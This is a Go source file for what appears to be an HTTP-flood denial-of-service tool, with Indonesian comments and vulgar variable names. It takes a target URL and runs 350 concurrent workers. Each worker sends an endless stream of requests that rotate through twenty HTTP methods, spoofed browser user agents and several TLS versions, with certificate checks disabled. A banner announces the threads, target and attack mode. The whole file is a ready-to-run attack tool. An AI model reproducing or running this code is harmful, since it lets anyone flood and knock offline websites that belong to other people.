// * DIZ FLYZE DEVELOPER
// * Made In Jawa Hama
package main
import (
"context"
"crypto/tls"
"fmt"
"math/rand"
"net"
"net/http"
"os"
"os/signal"
"runtime"
"sync"
"syscall"
"time"
)

// Mboh lali
const (
TendangJin = 350 // Seting ke 250 buat ngocok vps
JandaAnak = 2 * time.Second // Biarin
)

// > All ngentod
var ngentod = []string{
"GET",
"ACL",
"CHECKOUT",
"HEAD",
"POST",
"PUT",
"DELETE",
"PATCH",
"OPTIONS",
"COPY",
"MOVE",
"MKCOL",
"PROPFIND",
"LOCK",
"UNLOCK",
"TRACE",
"CONNECT",
"PURGE",
"REPORT",
"SEARCH",
}

// > Gausah Di Apa²in
var GuaGanteng = []string{
"Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/123.0.0.0 Safari/537.36",
"Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/122.0.0.0 Safari/537.36",
"Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/123.0.0.0 Safari/537.36 Edg/123.0.0.0",
"Mozilla/5.0 (Macintosh; Intel Mac OS X 13_6_1) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/123.0.0.0 Safari/537.36",
"Mozilla/5.0 (Macintosh; Intel Mac OS X 14_3) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/122.0.0.0 Safari/537.36",
"Mozilla/5.0 (Macintosh; Intel Mac OS X 14_3) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.4 Safari/605.1.15",
"Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:123.0) Gecko/20100101 Firefox/123.0",
"Mozilla/5.0 (Macintosh; Intel Mac OS X 14.3; rv:123.0) Gecko/20100101 Firefox/123.0",
"Mozilla/5.0 (Linux; Android 14; SM-S918B) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/123.0.0.0 Mobile Safari/537.36",
"Mozilla/5.0 (Linux; Android 14; SM-S928B) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/123.0.0.0 Mobile Safari/537.36",
"Mozilla/5.0 (Linux; Android 14; Pixel 8) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/123.0.0.0 Mobile Safari/537.36",
"Mozilla/5.0 (Linux; Android 13; 2211133G) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/122.0.0.0 Mobile Safari/537.36",
"Mozilla/5.0 (iPhone; CPU iPhone OS 17_4 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.4 Mobile/15E148 Safari/604.1",
"Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/123.0.0.0 Safari/537.36 OPR/109.0.0.0",
}

// > Perdi Sambo
var Memek_Pink = []uint16{
tls.VersionTLS10, // Biarin
tls.VersionTLS11, // Biarin
tls.VersionTLS12, // Biarin
tls.VersionTLS13, // Biarin
}

// > Biarin ae ini
var BeHa = http.Header{
"Accept": {"text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,*/*;q=0.8"},
"Accept-Language": {"id-ID,id;q=0.9,en-US;q=0.8,en;q=0.7"},
"Accept-Encoding": {"gzip, deflate, br"},
"Connection": {"keep-alive"},
"Upgrade-Insecure-Requests": {"1"},
"Sec-Fetch-Dest": {"document"},
"Sec-Fetch-Mode": {"navigate"},
"Sec-Fetch-Site": {"none"},
"Sec-Fetch-User": {"?1"},
}

// Ah ah crot
type Meki struct {
rng *rand.Rand
mu  sync.Mutex
}
func (wr *Meki) Intn(n int) int {
wr.mu.Lock()
defer wr.mu.Unlock()
return wr.rng.Intn(n)
}

// > Biarin ae udah maksimal ini
func init() {
runtime.GOMAXPROCS(runtime.NumCPU())
rand.Seed(time.Now().UnixNano())
}

// Transport Alergi Blok
func TeTeNyaBulet(tlsVersion uint16) *http.Transport {
return &http.Transport{
DialContext: (&net.Dialer{
Timeout: 2 * time.Second, // Biarin
KeepAlive: 3 * time.Second, // > Seting ke 3 buat vps
}).DialContext,
DisableKeepAlives: false, // Biarin
MaxIdleConns: 10000, // Biarin
MaxIdleConnsPerHost: 5000, // Biarin
MaxConnsPerHost: 0, // Biarin
IdleConnTimeout: 3 * time.Second, // > Seting ke 3 kalo pake vps
TLSClientConfig: &tls.Config{
InsecureSkipVerify: true, // Biarin
NextProtos: []string{"h2", "http/1.1"}, // Biarin
MinVersion: tlsVersion, // Biarin
MaxVersion: tlsVersion, // Biarin
PreferServerCipherSuites: true, // Biarin
},
ForceAttemptHTTP2: true, // Biarin
DisableCompression: false, // Biarin
TLSHandshakeTimeout: 1 * time.Second, // Biarin
ResponseHeaderTimeout: 1 * time.Second, // Biarin
}
}
type Crot_Dalam struct {
id int
Tempek string
Coli_enak map[uint16]*http.Transport
Colmek *http.Client
rand *Meki
}
func (w *Crot_Dalam) BikinAnak() *http.Request {
m := ngentod[w.rand.Intn(len(ngentod))]
ua := GuaGanteng[w.rand.Intn(len(GuaGanteng))]
tlsVer := Memek_Pink[w.rand.Intn(len(Memek_Pink))]
w.Colmek.Transport = w.Coli_enak[tlsVer]
req, _ := http.NewRequest(m, w.Tempek, nil)
req.Header = BeHa.Clone() // Bh pink nya dua kakak
req.Header.Set("User-Agent", ua)
return req
}

func (w *Crot_Dalam) run(ctx context.Context, wg *sync.WaitGroup) {
defer wg.Done()
for {
select {
case <-ctx.Done():
return
default:
req := w.BikinAnak()
resp, err := w.Colmek.Do(req)
if err == nil {
resp.Body.Close()
}
}
}
}

// Fungsi Main
func main() {
if len(os.Args) < 2 {
fmt.Fprintf(os.Stderr, "Contoh : %s <url>\n", os.Args[0])
os.Exit(1)
}
Tempek := os.Args[1]
// Biarin anjing gausah di ubah
fmt.Printf("\n⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⣴⡾⠃⠀⠀⠀⠀⠀⠀Runing : Termux\n")
fmt.Printf("⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⣀⣀⣀⣾⠋⠀⠀⠀⠀⠀⠀⠀⠀Server : None\n")
fmt.Printf("⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠘⠛⠻⢿⣷⣄⠀⠀⠀⠀⠀⠀⠀⠀Version : v1.3.0\n")
fmt.Printf("⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⢠⡾⢛⣿⣿⣶⣄⠙⠿⠀⠀⠀⠀⠀⠀⠀⠀Connection : Wifi\n")
fmt.Printf("⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⢠⡟⢀⣾⣿⣿⣿⣿⣷⡀⠀⠀⠀⠀⠀⠀⠀⠀Dns : dns.adguard.com\n")
fmt.Printf("⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⢀⡿⢀⣾⣿⣿⣿⣿⣿⣿⠀⠀⠀⠀⠀⠀⠀⠀⠀Requests By : Golang\n")
fmt.Printf("⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⣸⡇⣼⣿⣿⣿⣿⣿⣿⠃⠀⠀⠀⠀⠀⠀⠀⠀⠀Sumber : go.sum\n")
fmt.Printf("⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⢀⣿⣷⣿⣿⣿⣿⣿⡿⠁⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀Modifikasi : go.mod\n")
fmt.Printf("⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⣼⣿⣿⣿⣿⣿⣿⠏⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀Country : Indonesia\n")
fmt.Printf("⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⢠⣾⣿⣿⣿⣿⡿⠟⠁⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀Device : Redmi-Xiaomi\n")
fmt.Printf("⠀⠀⠀⠀⠀⠀⠀⠀⠀⣠⣶⣿⣿⣿⣿⠿⠋⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀Cpu : 8 Core\n")
fmt.Printf("⠀⠀⠀⠀⠀⠀⢀⣤⣾⣿⣿⣿⠿⠋⠁⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀Ram : 8+8 gb\n")
fmt.Printf("⠀⠀⠀⠀⣠⣶⡿⠿⠛⠋⠁⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀Rom : 256 gb\n")
fmt.Printf("\n🚀 All Method Sending\n")
fmt.Printf("━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━\n")
fmt.Printf("+ Threads : %d\n", TendangJin)
fmt.Printf("+ Target  : %s\n", Tempek)
fmt.Printf("+ Mode    : Kabeh Method\n")
fmt.Printf("+ Ulimit  : 32768\n")
fmt.Printf("+ Layers  : Sepen/Pitu/7\n")
fmt.Printf("━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━\n\n\n\n\n\n\n")
Coli_enak := make(map[uint16]*http.Transport)
for _, v := range Memek_Pink {
Coli_enak[v] = TeTeNyaBulet(v)
}
ctx, cancel := context.WithCancel(context.Background())
var wg sync.WaitGroup
for i := 0; i < TendangJin; i++ {
seed := time.Now().UnixNano() + int64(i)
src := rand.NewSource(seed)
Meki := &Meki{rng: rand.New(src)}
Colmek := &http.Client{
Transport: Coli_enak[Memek_Pink[i%len(Memek_Pink)]],
Timeout: JandaAnak,
}
w := &Crot_Dalam{
id: i,
Tempek: Tempek,
Coli_enak: Coli_enak,
Colmek: Colmek,
rand: Meki,
}
wg.Add(1)
go w.run(ctx, &wg)
}

// Biarin ini buat CTRL + C ( STOP )
sigChan := make(chan os.Signal, 1)
signal.Notify(sigChan, syscall.SIGINT, syscall.SIGTERM)
<-sigChan
fmt.Println("\n")
cancel()
wg.Wait()
}
